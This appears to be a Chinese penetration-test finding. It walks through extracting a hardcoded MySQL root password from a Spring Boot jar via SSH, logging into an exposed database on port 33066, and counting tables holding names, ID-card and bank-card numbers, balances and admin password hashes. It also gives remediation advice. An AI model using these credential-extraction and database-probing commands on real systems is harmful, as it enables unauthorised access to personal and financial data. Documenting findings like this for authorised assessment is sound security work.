# Spring Boot 制品内明文 MySQL root 口令 + 非默认端口公网暴露 → 多套业务库可读

## 0. 这条比"33066 能握手"多走了哪一步
- 仅证明"端口可连、能完成认证握手"（1045 回显真实出口 IP）只是**暴露面**；
- 本条证明：**制品里硬编码的 root 口令真实可用**，一个账号覆盖四套业务库共 399 张表，
  库内存在实名（姓名/身份证/银行卡）与资金（账户/订单）数据 ⇒ 从"可握手"升级为"数据可读"。
- 两条应作为**不同 finding** 分别记录：前者 medium（暴露面），后者 high（数据面）。

## 前置（按可达性从高到低，任一成立即可推）
1. 目标 MySQL 端口（本例非默认 **33066**，不是 3306，全端口扫才抓得到）对公网监听且无来源 ACL；
2. 能读到应用构建制品 `*.jar`（路径很多：应用服务器本地、备份/发布目录、对象存储、代码仓、或经前置链拿到 shell 后读取）；
3. root（或该账号）允许口令认证。

## 步骤

### ① 从制品里挖 datasource 口令（不落地解包，stdin 直读）
```bash
# 已拿到目标 shell 时（本例经前置链的 SSH 私钥，见备注）
ssh -i <key> -p <port> root@<host> \
  "unzip -p /opt/<app>/app/<app>.jar BOOT-INF/classes/application-test.yml | sed -n '1,70p'"
```
命中形态（Spring Boot + Druid 常见写法）：
```yaml
spring:
  datasource:
    druid:
      master:
        url: jdbc:mysql://localhost:33066/<db>?useUnicode=true&characterEncoding=utf8&...
        username: root
        password: <REDACTED>
```
同一文件里常还能捞到 druid 监控台口令（`druid.statViewServlet.login-username/-password`），
与本条互证（本例与已确认的 Druid 默认口令 admin/123456 一致）。

> 没有 shell 时的替代取法：`unzip -p` 本地副本 / `jar tf` 定位 / 备份目录 `*.jar.bak` /
> CI 产物桶 / 私有 registry 拉层（`docker save` 后逐层 grep）。核心只是"拿到这个 classpath 文件"。

### ② 命令行登录（本地 socket 与远端 TCP 都试）
```bash
# 目标机本地（最稳，绕开网络 ACL）
/www/server/mysql/bin/mysql -uroot -p'<REDACTED>' -S /tmp/mysql.sock -N -e "show databases;"

# 远端（若端口公网可达）
mysql -h <host> -P 33066 -uroot -p'<REDACTED>' --connect-timeout=8 -e "select version(),current_user();"
```
判据：返回库列表而非 `1045 Access denied` ⇒ 口令有效。

### ③ 量化影响面（只计数，不导出明细）
```sql
-- 一个账号覆盖多少库、多少表
select table_schema, count(*)
from information_schema.tables
where table_schema in ('<db1>','<db2>','<db3>','<db4>')
group by table_schema;
-- 本例：101 / 98 / 100 / 100 = 399 张表

-- 高敏表存在性与非空率（只统计，不 select 明细）
select count(*) as cert_total,
       sum(case when name<>''      then 1 else 0 end) as has_name,
       sum(case when id_card<>''   then 1 else 0 end) as has_idcard,
       sum(case when bank_no<>''   then 1 else 0 end) as has_bank
from <db>.user_certification;
-- 本例：24 / 24 / 24 / 23 ⇒ 真实姓名 + 身份证 + 银行卡

-- 资金面体量
select count(*), sum(balance) from <db>.user_account;   -- 36 个账户
select count(*), sum(money)   from <db>.user_order;     -- 25 笔 / 14290 元

-- 后台账号可离线破解面
select id,username,left(password,7),status from <db>.sys_user;  -- bcrypt $2a$10$
```

## 判据速查
| 观察 | 结论 |
|---|---|
| `mysql -u... -p...` 返回库列表 | 口令有效，数据面成立 |
| 1045 Access denied | 口令已轮换/错误 ⇒ 本条不成立（但暴露面仍在，另记一条） |
| information_schema 只见单库 | 影响面缩小为单库，降级 |
| `unzip -p` 取不到 password 字段 | "明文硬编码"不成立（可能走环境变量/配置中心） |

## 常见假阴性 / 坑
1. **只打 3306** —— 本例在 **33066**。必须全端口扫（`nmap -p-`）或从泄露的 DSN 里读真实端口。
2. 只看 `1045` 就收工 —— 那只证明"能握手"，必须拿真实口令验证到 `show databases`。
3. 制品里 `application-test.yml` / `application-prod.yml` 可能多层，`BOOT-INF/classes/` 下要全扫（`unzip -l | grep -i 'application.*ya\?ml'`）。
4. 口令可能含特殊字符，命令行要单引号包裹，或走 `MYSQL_PWD` 环境变量避免进 history。
5. 别 export 明细 —— 只做 `count(*)` / `column_name` 就能定量，越界会放大处置成本。

## 边界与副作用
- 仅执行 `show databases` / `select count(*)` / `select column_name` / 一次表结构列举；
- **未导出明细、未修改数据、未新建数据库账号**；
- 口令仅用于验证与凭据登记，不在目标侧留文件。

## 修复建议（给报告用）
1. 立即轮换 MySQL root 口令；每个应用独立最小权限账号，禁止跨库共用 root；
2. 33066/33060 停止公网监听，绑 127.0.0.1 或加安全组白名单；
3. 制品内移除明文口令，改 KMS / 环境变量 / 配置中心注入；
4. 敏感列（id_card / bank_no）加密存储 + 访问审计 + 脱敏视图；
5. 后台 bcrypt 口令统一做强度审计。